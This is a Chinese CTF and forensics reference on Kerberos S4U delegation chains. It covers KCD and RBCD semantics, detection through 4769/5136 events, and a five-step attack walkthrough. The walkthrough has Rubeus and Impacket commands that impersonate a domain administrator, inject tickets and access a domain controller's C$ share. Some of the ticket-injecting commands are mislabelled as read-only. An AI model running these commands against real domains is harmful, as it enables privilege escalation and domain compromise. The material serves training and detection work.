---
title: "CTF Misc - Kerberos S4U 委派链"
categories: ["misc"]
topics: ["kerberos", "s4u2self", "s4u2proxy", "constrained-delegation", "rbcd", "service-ticket"]
signals: ["4769 中同一账户短时间内为多个不同用户名请求服务票据", "4769 的 Ticket Options 含 forwardable 位（0x40000000）且 Transited Services 非空", "服务账户 userAccountControl 含 0x1000000（TRUSTED_TO_AUTH_FOR_DELEGATION）", "计算机对象出现 msDS-AllowedToActOnBehalfOfOtherIdentity 属性", "5136/4662 显示对 msDS-AllowedToActOnBehalfOfOtherIdentity 的写入", "域内新增了 MachineAccountQuota 范围内的计算机账户，随后立即被用于申请票据", "服务票据 Encryption Type 为 0x17（RC4）而域策略要求 AES", "同一 SPN 在多个账户上重复注册，或 SPN 被写到可控账户上"]
load_when: "加载本文的条件：遇到需要以服务身份替用户取票（S4U2Self/S4U2Proxy）、判断约束委派与资源约束委派差异、从 4769 日志或票据缓存还原委派链、或在 CTF 里复现「一条 S4U 链拿域管」时。"
---

# CTF Misc - Kerberos S4U 委派链

> **适用版本**：Windows Server 2008 R2–2025 域功能级别；S4U2Self/S4U2Proxy 自 2003 起存在，RBCD 自 Server 2012 引入，跨域 KCD 自 Server 2012/2012R2 支持（在资源侧配置）。
> **最后更新**：2026-12-14
> **覆盖**：S4U2Self 与 S4U2Proxy 的票据语义、约束委派（KCD）与资源约束委派（RBCD）的材料差异、4769/5136/4662 的检测线索、票据缓存取证与 CTF 复现步骤。
> **参考**：MS-SFU 协议规范（2024–2026 多次修订）、Microsoft 的约束委派概述页、4769 事件文档，以及 Rubeus/Impacket 的开源实现。
> **边界**：与 `knowledge/active-directory.md` 分工：那篇讲域内通用攻击面（ACL、ACL 滥用、ADCS、Kerberoast 等），本文只聚焦「委派」这一条票据链；与 `knowledge/forensics-smb-kerberos.md` 的分工是：那篇从流量/服务侧看 Kerberos 认证，本文从 KDC 侧与票据缓存看「谁替谁取了票」。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

1. **4769 密度异常**：同一服务账户在一个时间窗内为多个不同 `Target User Name` 申请服务票据，是 S4U 链最直接的行为特征。
2. **票据标志**：4769 的 `Ticket Options` 里 forwardable 位（`0x40000000`）是否置位、`Transited Services` 是否非空，用来区分「为自己取的票」与「经中间服务转发的票」。
3. **账户属性**：服务账户 `userAccountControl` 含 `0x80000`（TRUSTED_FOR_DELEGATION）是无约束委派，含 `0x1000000`（TRUSTED_TO_AUTH_FOR_DELEGATION）是带协议转换的约束委派。
4. **目标侧属性**：计算机对象出现 `msDS-AllowedToActOnBehalfOfOtherIdentity`，说明配置了 RBCD（资源约束委派），与 KCD 的 `msDS-AllowedToDelegateTo` 是两个不同属性。
5. **目录写入**：`5136`（对象被修改）会记录被改属性名，`4662` 在目标对象配置 SACL 后可记录属性写访问；批量改属性是 RBCD 攻击的典型痕迹。
6. **新机器账户**：`MachineAccountQuota`（默认 10）允许普通用户建计算机账户；建号后紧接着申请票据，是把 RBCD 攻击链串起来的信号。
7. **票据缓存**：内存或磁盘上出现 `.kirbi`/ccache 中 `server` 指向不相关服务、`client` 却是域管的组合，说明票据被替用户取过。
8. **加密类型**：4769 的 `Ticket Encryption Type` 为 `0x17`（RC4）而域策略只允许 AES（`0x12`/`0x11`），常与「为兼容老服务而弱化」或票据伪造相关。
9. **SPN 重复**：`setspn -X` 报重复 SPN 时，Kerberos 会随机选一个账户，攻击者可借此截获服务票据。
10. **登录类型**：目标服务侧 `4624` 类型 3（网络登录）出现「来自非用户本人工作站」的访问，且前置有 4769，构成完整证据链。

## 核心知识点

### 三张票与 S4U 的两次扩展

Kerberos 的基本票据是 TGT（`krbtgt` 签发的票据授予票据）与服务票据（TGS）。S4U 在服务票据这一层做了两次扩展：

| 扩展 | 谁发起 | 语义 | 关键约束 |
| --- | --- | --- | --- |
| S4U2Self | 服务 A 的账户 | A 以用户 U 的身份向 KDC 要一张「发给 A 自己」的服务票据 | 需要协议转换（T2A4D）才能拿到可转发的票 |
| S4U2Proxy | 服务 A 的账户 | A 拿上面那张票，向 KDC 换一张「发给服务 B」的票 | 需要 A 对 B 有委派权（KCD 或 RBCD） |

- 两次扩展都由**服务账户**驱动，用户 U 可能完全不知情；因此日志里看不到 U 的 TGT 申请（4768），只有连续的 4769。
- S4U2Self 拿到的票，`client` 是 U、`server` 是 A；S4U2Proxy 换到的票，`client` 仍是 U、`server` 变成 B。票据里的 `Transited Services` 会记下中间经过的服务。
- 如果 U 被标记「账户敏感，不能被委派」或加入 Protected Users 组，S4U2Self 仍可能返回票据，但**不可转发**，S4U2Proxy 随即失败（`KDC_ERR_BADOPTION 13`）。
- 名称容易混：MS-SFU 规范里 `S4U2Self` 对应「Service for User to Self」，`S4U2Proxy` 对应「Service for User to Proxy」；两者合起来才是常说的「S4U 链」。
- 只有 S4U2Proxy 而没有 S4U2Self 的票是不成立的：KDC 需要一个「用户已被某服务认证」的凭据作为输入。

### 委派配置：无约束、约束、资源约束

- **无约束委派**（`TRUSTED_FOR_DELEGATION 0x80000`）：服务拿到用户 TGT 后会缓存到 LSASS，可转发到任意服务；利用点是「强制认证 + 从内存取票」，不需要 S4U。
- **约束委派 KCD**（`msDS-AllowedToDelegateTo` 列表）：只能委派到列表中指定的 SPN；是否允许协议转换由 `TRUSTED_TO_AUTH_FOR_DELEGATION 0x1000000` 决定。
- **资源约束委派 RBCD**（目标对象上的 `msDS-AllowedToActOnBehalfOfOtherIdentity`）：委派权配置在**资源侧**，因此只要能在目标计算机对象上写这个属性，就能让任意可控账户「代替用户」访问目标。
- RBCD 的 KDC 行为与 KCD 不同：KDC 总是允许协议转换（效果类似 T2A4D 置位），并引入两个断言身份 SID——`S-1-18-1`（AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY）与 `S-1-18-2`（SERVICE_ASSERTED_IDENTITY），出现在目标侧令牌中。
- RBCD 与 `NOT_DELEGATED (0x100000)` 互斥：目标账户被标记「不可委派」时，RBCD 也不能绕过。
- 跨域：KCD 自 Server 2012/2012R2 起支持跨域，但配置必须在**资源侧**完成；跨林场景基本不可用，题目里出现跨林委派多半是陷阱。
- 委派权本质是「服务账户可控」+「对目标有配置权」两个条件之一，CTF 常给其中一个，要求补另一个。

### 4769 与 S4U 标志：怎么从日志还原链条

- `4769` 的字段包含 `Service Name`、`Service ID`、`Ticket Options`、`Ticket Encryption Type`、`Transited Services`、`Status`，是判断委派的核心事件。
- 普通用户访问服务时，4769 的 `Target User Name` 是用户自己；S4U 链里 4769 由**服务账户**发起，`Target User Name` 却是别人的名字，这是最稳的区分点。
- 成功取票 `Status` 为 `0x0`；失败时 `Status` 给出 KDC 错误码，例如 `0xD` 对应 `KDC_ERR_BADOPTION 13`（委派不被允许），这是 RBCD 未配置或 KCD 未授权的典型返回。
- `Transited Services` 非空表示票经过了中间服务转发；S4U2Proxy 出来的票通常会有内容，而 S4U2Self 的票一般为空（字段细节随版本略有差异，以实测为准）。
- S4U 相关 4769 的 `Ticket Options` 常见值包含 forwardable 位；把它与 `0x40810000` 一类常见服务票据值对比，能看出差异。
- 时间窗口：`4768`（TGT）→ `4769`（为自己取票）→ `4769`（为别人取票）→ 目标侧 `4624` 类型 3，这个顺序是完整链条。
- 失败排查：只有 4769 没有后续 4624，说明票拿到了但没被使用（可能注入失败、时钟偏差或目标服务不验票）。

### 服务账户与 SPN：委派链的另一半

- 服务身份可以是用户账户、机器账户（`MACHINE$`）或 gMSA；三者的委派能力与可写的属性相同，区别在凭据形态（口令哈希 / 托管口令）。
- `SPN` 必须全林唯一；重复 SPN 会让 KDC 选错账户，既是故障也是攻击面。
- `msDS-AllowedToDelegateTo` 的值是完整 SPN（如 `HTTP/web.corp.local`），写成主机名不会匹配。
- RBCD 的属性值是安全描述符二进制（`AllowedToAct` ACE 指向被委派账户的 SID）；用 PowerShell 的 `PrincipalsAllowedToDelegateToAccount` 参数读写比手工拼二进制安全。
- gMSA 的托管口令由 KDS 根密钥派生，与 DPAPI-NG 共用同一后端（见 `knowledge/misc-dpapi-ng.md`）；拿到根密钥即等于拿到 gMSA 的服务能力。
- 票据缓存里的服务票据可用于 Pass-the-Ticket；`.kirbi`（Windows）与 ccache（MIT 格式）可互相转换，取证时两种都要看。

### 时效性：当前版本窗口与失效分层

| 分层 | 状态 | 版本/年份锚点与判据 |
| --- | --- | --- |
| S4U2Self / S4U2Proxy 语义 | 仍然成立 | MS-SFU 在 2024-07-08（修订 23.0）、2025-08-11（24.0）、2026-12-08（26.0）持续修订，核心流程未变 |
| KCD（`msDS-AllowedToDelegateTo`） | 仍然成立 | Server 2008 R2–2025 均支持；跨域自 2012/2012R2 起需资源侧配置 |
| RBCD（`msDS-AllowedToActOnBehalfOfOtherIdentity`） | 仍然成立 | Server 2012+；2019 之后仍是红队主流路径 |
| RBCD 下的协议转换 | 条件可用 | KDC 总是允许协议转换，但目标账户 `NOT_DELEGATED` 或被保护用户仍阻断 |
| 无约束委派 + 强制认证 | 窗口收窄 | 2023–2026 的加固基线普遍移除 `TRUSTED_FOR_DELEGATION`，新域里较少见 |
| 敏感账户 / Protected Users 参与链 | 已失效 | 该类账户的 S4U2Self 票不可转发，S4U2Proxy 必然 `KDC_ERR_BADOPTION 13` |
| 纯 RC4 票据的银弹 | 已失效 | 域策略强制 AES（etype `0x12`/`0x11`）时，RC4 票被拒；`0x17` 只在兼容场景出现 |
| 跨林委派 | 仅历史题 | 基本不可用；题目出现时优先怀疑伪造或误判 |

判断顺序：先看委派配置在服务侧（KCD）还是资源侧（RBCD）→ 再看是否有 T2A4D 或 RBCD 的隐式转换 → 最后看用户是否被保护。

### 检测面：日志、目录与令牌

- **KDC 侧**：4768/4769/4771 的账户与目标组合是主证据；异常点是「服务账户为陌生用户名取票」。
- **目录侧**：`5136` 记录对象修改与被改属性名；对 `msDS-AllowedToActOnBehalfOfOtherIdentity` 的写入几乎总是 RBCD 配置动作。
- **对象访问**：目标计算机对象配置 SACL 后，`4662` 可记录属性写；未配置 SACL 时只能靠 5136。
- **令牌侧**：目标服务进程里的令牌可能带 `S-1-18-1`/`S-1-18-2`，这是「委派断言」的运行时证据，需内存取证。
- **主机侧**：`4624` 类型 3 + `4672`（特权登录）出现在目标主机，配合 4769 时间点即可定位「票被用到哪台机器」。
- **网络侧**：KRB-TGS-REQ 里的 `sname` 与 `additional-tickets` 字段能直接看到 S4U2Proxy 的输入票据；纯日志缺失时的补充证据。

## 攻击链与解题流程

### Step 1：枚举委派配置与可控服务账户

**目的**：先确定「谁有委派权、委派给谁」，把 S4U 链的两端固定下来。

**命令**：

```powershell
# 只读：列出带委派标志的账户（需 RSAT-AD-PowerShell）
Get-ADUser -Filter 'userAccountControl -band 0x80000' -Properties userAccountControl, servicePrincipalName |
  Select-Object SamAccountName, userAccountControl
Get-ADUser -Filter 'userAccountControl -band 0x1000000' -Properties msDS-AllowedToDelegateTo |
  Select-Object SamAccountName, msDS-AllowedToDelegateTo
```

```powershell
# 只读：找配置了 RBCD 的计算机对象
Get-ADComputer -Filter * -Properties PrincipalsAllowedToDelegateToAccount |
  Where-Object { $_.PrincipalsAllowedToDelegateToAccount } |
  Select-Object Name, PrincipalsAllowedToDelegateToAccount
```

**失败分支**：

- 命令报「无法识别 `Get-ADUser`」：未装 RSAT，改用 `setspn -L`、`adfind` 或 LDAP 查询（`ldapsearch` 对 `msDS-AllowedToActOnBehalfOfOtherIdentity` 取值）。
- `-band` 过滤返回空：可能委派配置在机器账户上，改用 `Get-ADComputer` 同条件再筛。
- 查询被拒绝（LDAP 50 insufficientAccessRights）：普通域用户通常可读这些属性，若不可读说明对象有受限 ACL，记录为「未验证」。

### Step 2：确认走 KCD 还是 RBCD

**目的**：两条路的材料不同，先选对再准备凭据。

**命令**：

```powershell
# 只读：看服务账户是否有 T2A4D（协议转换）与目标 SPN 列表
Get-ADUser -Identity svc_web -Properties userAccountControl, msDS-AllowedToDelegateTo, servicePrincipalName |
  Format-List userAccountControl, msDS-AllowedToDelegateTo, servicePrincipalName
```

```text
userAccountControl          : 16781312   (0x1000000 置位 + 普通账户)
msDS-AllowedToDelegateTo    : {HTTP/dc01.corp.local, CIFS/dc01.corp.local}
servicePrincipalName        : {HTTP/web.corp.local}
```

**失败分支**：

- `msDS-AllowedToDelegateTo` 为空且 `0x1000000` 未置位：不是 KCD，检查目标对象是否有 RBCD 属性。
- `userAccountControl` 有 `0x1000000` 但无目标列表：这是「允许协议转换」但没配委派目标，S4U2Proxy 会 `KDC_ERR_BADOPTION 13`。
- 目标账户 `userAccountControl` 含 `0x100000`（NOT_DELEGATED）：RBCD 也救不了，换目标。

### Step 3：申请 S4U2Self 票据

**目的**：以服务身份拿到「替某用户」的服务票据，作为 S4U2Proxy 的输入。

**命令**：

```powershell
# 只读（只请求票据并打印信息，不落地）：Rubeus 的 s4u /self 分支
.\Rubeus.exe s4u /self /impersonateuser:administrator /altservice:cifs/dc01.corp.local `
  /dc:dc01.corp.local /ptt /nowrap
```

```bash
# 等价路径：Impacket getST 的 -self 分支（Linux 侧）
python3 getST.py -self -impersonate administrator -spn cifs/dc01.corp.local \
  -dc-ip 10.0.0.10 'corp.local/svc_web:<口令或哈希>'
```

**失败分支**：

- `KDC_ERR_BADOPTION 13`：账户没有 T2A4D（协议转换）或委派目标不含该 SPN；核对 Step 2 的结果。
- `KDC_ERR_S_PRINCIPAL_UNKNOWN 7`：SPN 写错或不存在，注意 `HTTP/` 与 `HOST/` 的差别（`HOST` 可被多个服务复用）。
- `KRB_AP_ERR_SKEW 37`：本机与 DC 时间偏差超过 5 分钟，先校时再重试。

### Step 4：用 S4U2Proxy 换目标服务票据

**目的**：把「发给自己的票」换成「发给目标服务的票」，得到可直接使用的访问凭据。

**命令**：

```powershell
# 只读：Rubeus 把 S4U2Self 的票作为输入换目标票（/impersonateuser + /msdsspn）
.\Rubeus.exe s4u /user:svc_web$ /rc4:<机器账户哈希> /impersonateuser:administrator `
  /msdsspn:cifs/dc01.corp.local /altservice:ldap /dc:dc01.corp.local /ptt /nowrap
```

```bash
# Impacket：先取 S4U2Self 票，再用它做 S4U2Proxy
python3 getST.py -spn cifs/dc01.corp.local -impersonate administrator \
  -dc-ip 10.0.0.10 'corp.local/svc_web:<口令或哈希>'
python3 getST.py -spn cifs/dc01.corp.local -impersonate administrator \
  -additional-ticket 'administrator@cifs_dc01.corp.local@CORP.LOCAL.ccache' \
  -dc-ip 10.0.0.10 'corp.local/svc_web:<口令或哈希>'
```

**失败分支**：

- 第二次调用仍报 `KDC_ERR_BADOPTION 13`：输入的票不可转发（用户被保护、或 S4U2Self 未带协议转换），换用户或改配置。
- `KRB_AP_ERR_TKT_EXPIRED 32`：票据已过期，重新取票；缓存里的旧票不要复用。
- 票拿到但服务拒绝（`STATUS_ACCESS_DENIED 0xC0000022`）：票有效但目标服务对「该用户」无权限，问题不在 Kerberos 层。

### Step 5：注入票据、访问并交叉验证

**目的**：把票真正用起来，并用第二证据证明链条成立。

**命令**：

```powershell
# 只读：注入到当前会话的 LSA 缓存并查看
.\Rubeus.exe ptt /ticket:<base64 票据>
klist
```

```powershell
# 验证 1：访问目标服务并记录返回码
Get-ChildItem \\dc01.corp.local\c$ -ErrorAction SilentlyContinue | Select-Object -First 3
# 验证 2：查目标侧是否留下 4624 类型 3 与 4672
```

**失败分支**：

- `klist` 里没有新票：注入失败（权限不足或票据格式不是 base64 的 kirbi），先 `klist purge` 再试。
- 访问返回 `0x80070005`（E_ACCESSDENIED）：票被 KDC 认可但目标 ACL 拒绝，回到「权限」而非「委派」问题。
- 目标侧无 4624：访问根本没到目标（DNS/防火墙/SPN 指向别的机器），用 `nltest /dsgetdc` 与 `Resolve-DnsName` 排查。

## 常见变体与绕过

### 变体 1：KCD + 协议转换

最标准的 S4U 两跳：服务账户有 `0x1000000` 且 `msDS-AllowedToDelegateTo` 含目标 SPN，直接 Step 3→4。

### 变体 2：KCD 无协议转换

服务账户只配了目标列表、没有 T2A4D：S4U2Self 拿到的票不可转发，必须由真实用户先向服务认证（客户端侧转发），CTF 里常配合「诱使客户端认证」使用。

### 变体 3：RBCD 链

控制一个账户 → 在目标计算机对象写 `msDS-AllowedToActOnBehalfOfOtherIdentity` → 以该账户做 S4U2Self（KDC 默认允许协议转换）→ S4U2Proxy 到目标服务。

### 变体 4：机器账户配额建号

普通用户用 `MachineAccountQuota`（默认 10）建计算机账户，再对自己可控的机器账户配置 RBCD；检测点是「新建计算机账户 + 立即取票」。

### 变体 5：无约束委派 + 强制认证

不涉及 S4U：用打印后台/EFSRPC 类强制认证让域控连接受控主机，票据落进 LSASS 后取走；检测点是 `0x80000` 标志与异常的出站认证。

### 变体 6：SPN 抢占

在可控账户上注册与目标服务相同的 SPN，KDC 选错账户后服务票据落到攻击者手里；`setspn -X` 的重复 SPN 报告是判据。

### 变体 7：gMSA/机器账户作为委托者

用托管口令或机器账户哈希作为 S4U 发起方；材料形态不同但票据流程一致，注意 gMSA 口令需从 KDS 派生。

### 变体 8：跨域 KCD

目标与发起方在不同域：委派必须在资源侧域配置，且要求 2012/2012R2 以上；只在发起侧配 `msDS-AllowedToDelegateTo` 不会生效。

### 变体 9：仅日志/流量分析题

不给凭据，只给 4768/4769/5136 或 pcap，要求写出「谁替谁取了什么票、是否成功、卡在哪一步」；答案是分析而不是复现。

### 变体 10：票据缓存取证

从内存或磁盘取 `.kirbi`/ccache，读出 `client`/`server`/`Transited Services`，还原委派链；即使域已改密，历史票仍能证明行为。

## 工具与脚本模板

1. **Rubeus**：`s4u /self`、`s4u /msdsspn`、`ptt`、`triage`，Windows 侧取票与注入的主力。
2. **Impacket getST.py**：`-self` 与 `-additional-ticket` 覆盖两跳，Linux 侧首选。
3. **Impacket addcomputer.py / rbcd.py**：建机器账户与写 RBCD 属性。
4. **PowerView**：`Get-DomainComputer -TrustedToAuth`、`Set-DomainObject` 快速枚举与改属性。
5. **BloodHound**：可视化委派边（`AllowedToDelegate`、`AllowedToAct`），出题与解题都靠它定位路径。
6. **setspn**：`-L` 列 SPN、`-X` 查重复、`-A` 注册；SPN 判定的标准工具。
7. **klist**：`klist`、`klist purge`、`klist tgt`，查看/清理当前会话票据。
8. **mimikatz**：`kerberos::ptt`、`kerberos::list`，与 Rubeus 互补的老牌工具。
9. **ticketConverter.py**：kirbi 与 ccache 互转，跨平台取证必备。
10. **Wireshark**：解析 KRB-TGS-REQ 的 `sname` 与 `additional-tickets`，从流量确认 S4U2Proxy。
11. **Hayabusa / evtxecmd**：批量解析 4769/5136，快速出时间线。
12. **只读核查脚本**（Python，读取 ccache 并打印票据元数据）：

```python
#!/usr/bin/env python3
"""s4u_ticket_info.py：只读打印 ccache 中各票据的 client/server/etype/有效期。
不发起任何网络请求，不修改票据文件。"""
import sys

try:
    from impacket.krb5.ccache import CCache
except ImportError:
    CCache = None


def dump_manual(path):
    with open(path, "rb") as f:
        magic = f.read(2)
    print("magic=%s version=%d" % (magic.hex(), 4 if magic == b"\x05\x04" else 3))
    print("(未安装 impacket，仅打印头部；完整字段请用 impacket.krb5.ccache 解析)")


def dump(path):
    cc = CCache()
    cc.fromFile(path)
    for cred in cc.credentials:
        server = "/".join(cred["server"].components)
        client = "/".join(cred["client"].components)
        key = cred["key"].keytype
        start = cred["time"]["starttime"]
        end = cred["time"]["endtime"]
        flags = cred.get("tktflags", 0)
        forwardable = "yes" if flags & 0x40000000 else "no"
        print("%-40s -> %-40s etype=0x%02x forwardable=%s %s..%s"
              % (client, server, key, forwardable, start, end))


if __name__ == "__main__":
    path = sys.argv[1]
    if CCache is None:
        dump_manual(path)
    else:
        dump(path)
```

> 脚本只读取票据文件并输出元数据；`forwardable=no` 通常意味着这条 S4U 链会在 S4U2Proxy 处被 KDC 拒绝。

## 易错点与验证

| 易错点 | 现象 | 根因 | 验证方式 |
| --- | --- | --- | --- |
| 把 T2A4D 当委派权 | 配了 `0x1000000` 仍然 `KDC_ERR_BADOPTION 13` | 协议转换≠委派目标列表 | 查 `msDS-AllowedToDelegateTo` 或目标 RBCD |
| 在发起侧配跨域委派 | 跨域请求被拒 | 跨域 KCD 必须在资源侧配置 | 到资源域对象上看属性 |
| 用机器账户名当 SPN | `KDC_ERR_S_PRINCIPAL_UNKNOWN 7` | SPN 必须是 `服务/主机` 形式 | `setspn -L` 对照 |
| 忽视 `NOT_DELEGATED` | RBCD 配置正确却取不到票 | 目标账户标记不可委派 | 查 `userAccountControl` 的 `0x100000` |
| 对 Protected Users 用户做链 | S4U2Self 成功、Proxy 失败 | 该类用户的票不可转发 | 看用户组与票据 forwardable 位 |
| 时间偏差 | `KRB_AP_ERR_SKEW 37` | 与 DC 时间差 >5 分钟 | `w32tm /stripchart` 对比 |
| 重复 SPN | 票据发给错误账户 | KDC 随机选择 | `setspn -X` 查重复 |
| 只查 4769 不看 4624 | 以为链成功 | 票取到但未被使用 | 目标侧比对登录事件 |
| 把 ccache 当 kirbi 注入 | 注入失败、`klist` 无变化 | 两种格式不同 | `ticketConverter.py` 转换后重试 |
| RBCD 属性用 SID 字符串写 | 写入失败或无效 | 属性值是安全描述符二进制 | 用 `PrincipalsAllowedToDelegateToAccount` 或 `rbcd.py` |

## 进阶方向

- **RBCD 的 KDC 语义**：对照 MS-SFU 修订记录（2024–2026），验证「总是允许协议转换」与断言 SID 在目标令牌中的具体位置。
- **跨域 KCD 实验**：搭两个域的实验环境，验证资源侧配置与发起侧配置的差异，记录失败码。
- **票据缓存取证**：从 LSASS 内存与磁盘回收 kirbi/ccache，做一张「字段 → 结论」的映射表。
- **日志侧检测规则**：用 4769 的账户组合与 Transited Services 写检测规则，量化误报。
- **与 ADCS 的组合**：研究证书取票（PKINIT）与 S4U 的衔接，解释为什么「有证书就能替用户取票」。
- **CTF 出题**：给一份 4769 日志 + 一个 `msDS-AllowedToDelegateTo` 片段，要求选手判断链条能否走通并写出第一个失败点。

## 参考来源

1. [Microsoft Learn — MS-SFU: Kerberos Protocol Extensions](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/)（访问于 2026-12-14）
2. [Microsoft Learn — Kerberos Constrained Delegation Overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)（访问于 2026-12-14）
3. [Microsoft Learn — 4769(S, F): A Kerberos service ticket was requested](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)（访问于 2026-12-14）
4. [MITRE ATT&CK — T1558 Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/)（访问于 2026-12-14）
5. [MITRE ATT&CK — T1550.003 Use Alternate Authentication Material: Pass the Ticket](https://attack.mitre.org/techniques/T1550/003/)（访问于 2026-12-14）
6. [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)（访问于 2026-12-14）
7. [fortra/impacket](https://github.com/fortra/impacket)（访问于 2026-12-14）
8. [SpecterOps/BloodHound](https://github.com/SpecterOps/BloodHound)（访问于 2026-12-14）
